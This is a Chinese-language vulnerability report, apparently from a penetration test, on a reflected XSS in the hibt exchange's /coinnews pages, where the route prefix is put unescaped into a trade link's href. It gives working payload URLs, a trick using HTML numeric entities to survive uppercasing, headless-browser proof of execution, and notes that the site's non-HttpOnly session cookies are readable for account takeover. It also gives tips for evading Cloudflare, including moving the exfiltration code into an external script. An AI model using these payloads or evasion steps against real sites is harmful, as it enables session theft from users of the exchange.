# hibt OTC 前台 /coinnews/<prefix>-<id> 交易链接 href 未转义 → 反射型 XSS

## 结论
SSR 资讯页模板：
`Step 1: Enter the <a style="cursor: pointer;color: var(--hibt-txt-green)" href="/trade/<SYMBOL>-USDT"><SYMBOL>/USDT</a> spot trading page`

`<SYMBOL>` 由路由第一段 prefix 生成，仅做 `toUpperCase()`，**未做 HTML 属性转义**，直接拼进 href 属性。
→ `%22` 可闭合 href，`%20` 分隔即可注入任意属性；配合 `&#xNN;` HTML 数字实体绕过 `toUpperCase`，可注入 `onmouseover` 等事件处理器，构成反射型 XSS。

同类转义对比：canonical / hreflang 只保留百分号编码、面包屑 href 与正文使用 `&quot;` 实体，唯独该交易锚点为原始拼接 → 模板单点漏转义。

## 前置条件
- 无需账号 / Cookie / 自定义头，匿名 GET 即可触发。
- 受害者使用浏览器打开构造的 URL，并把鼠标移过页面中的「<SYMBOL>/USDT」交易链接（事件属性注入，需交互）。
- 目标为 hibt 系 SSR 前台；Cloudflare 前置（WAF 边界见下）。

## Step 0 基线
```
GET /coinnews/BTC-2 HTTP/1.1
Host: www.hibt.com
User-Agent: $ARTEX_UA
```
→ `HTTP/1.1 200`，1311011B，页面含：
```html
Step 1: Enter the <a ... href="/trade/BTC-USDT">BTC/USDT</a>
```

## Step 1 属性注入（证明 href 未转义）
```
GET /coinnews/Xz7%22%20z%3D%22zY-2 HTTP/1.1
Host: www.hibt.com
```
→ 200，392436B：
```html
<a style="cursor: pointer;color: var(--hibt-txt-green)"  href="/trade/XZ7" Z="ZY-USDT">XZ7" Z="ZY/USDT</a>
```
双引号闭合成立，新属性 `Z` 落地（不是 `&quot;` 实体）。

## Step 2 事件处理器注入（绕过 toUpperCase）
服务端把整段 prefix 大写；`onmouseover=name=1` 会被变成 `ONMOUSEOVER=NAME=1` 而失效。
改用 HTML 数字实体承载 JS 字母（实体前缀 `x` 大写为 `X` 仍合法）：

原始 payload（解码后）：`Xz7" onmouseover="&#x6e;&#x61;&#x6d;&#x65;=1" z="zY-2`

URL：
```
GET /coinnews/Xz7%22%20onmouseover%3D%22%26%23x6e%3B%26%23x61%3B%26%23x6d%3B%26%23x65%3B%3D1%22%20z%3D%22zY-2 HTTP/1.1
Host: www.hibt.com
```
→ 200，393595B：
```html
<a style="cursor: pointer;color: var(--hibt-txt-green)"  href="/trade/XZ7" ONMOUSEOVER="&#X6E;&#X61;&#X6D;&#x65;=1" Z="ZY-USDT">XZ7" ONMOUSEOVER="&#X6E;..." Z="ZY/USDT</a>
```
浏览器把 `&#X6E;&#X61;&#X6D;&#X65;` 解码为 `name`，处理器即 `name=1`。

## Step 3 浏览器真实执行
Playwright + Chrome headless（经同一代理）打开 Step 2 URL：
```js
STATUS 200
ANCHORS [{"href":"/trade/XZ7",
          "attrs":["style=cursor: pointer;color: var(--hibt-txt-green)",
                   "href=/trade/XZ7","onmouseover=name=1","z=ZY-USDT"],
          "onmouseover_type":"function"}]

document.querySelector('a[href="/trade/XZ7"]')
  .dispatchEvent(new MouseEvent('mouseover',{bubbles:true}))

RESULT {"found":true,
        "before":{"attr":"name=1","name":"","wname":""},
        "after" :{"name":"1","wname":""},
        "cookie":"bget_sys_lang_code=en_US"}
```
→ 处理器在 `www.hibt.com` 源内执行；同源 `document.cookie` 可读。登录态 cookie 为 `bget_token` / `bget_key`（30 天会话票据，非 HttpOnly 可被 JS 读取），因此可升级为管理员会话获取 / ATO。

## WAF 边界（Cloudflare）
同一注入点，值里含 `alert(` / `document.cookie` / 大量连续实体时返回：
```
HTTP/1.1 403
Cloudflare "Sorry, you have been blocked"  (5657B)
```
例：`/coinnews/Xz7%22%20ONMOUSEOVER%3D%22%26%23x61%3B...%3B%281%29%22%20z%3D%22zY-2` → 403。
打法：先用无敏感关键字的 `%22 z%3D%22z` 证明属性注入；事件处理器用实体拆字母；真正的外带逻辑放外部短名 JS 或延长链，避免一次塞入多个被拦 token。

## 判据汇总
| 步骤 | 成立标志 |
|---|---|
| Step 0 | 200 且含 `href="/trade/BTC-USDT"` |
| Step 1 | 源码出现 `href="/trade/XZ7" Z="ZY-USDT"` |
| Step 2 | 源码出现 `ONMOUSEOVER="&#X6E;...=1"`（实体未被 `&quot;` 转义） |
| Step 3 | anchor `onmouseover` typeof function，事件派发后 `a.name` 变 `1`，`document.cookie` 可读 |

## 常见失败原因
- 走代理拿到 CF 挑战页/代理页 → 误判无反射，先 `--noproxy '*'` 做基线。
- 事件属性名/值里写小写字母 → 被 `toUpperCase` 破坏，必须用 `&#xNN;` 数字实体。
- payload 未留尾部 `z="zY` 收尾 → 模板拼接 `-USDT` 和正文回显会破坏 HTML 结构。
- 把 `document.cookie`/`alert(` 直接写进 payload → CF 403，以为不存在。
- 用 `%3Cscript%3E` 打尖括号 → 页面正文/其他位置反而被转义，只有 href 属性这一处未转义。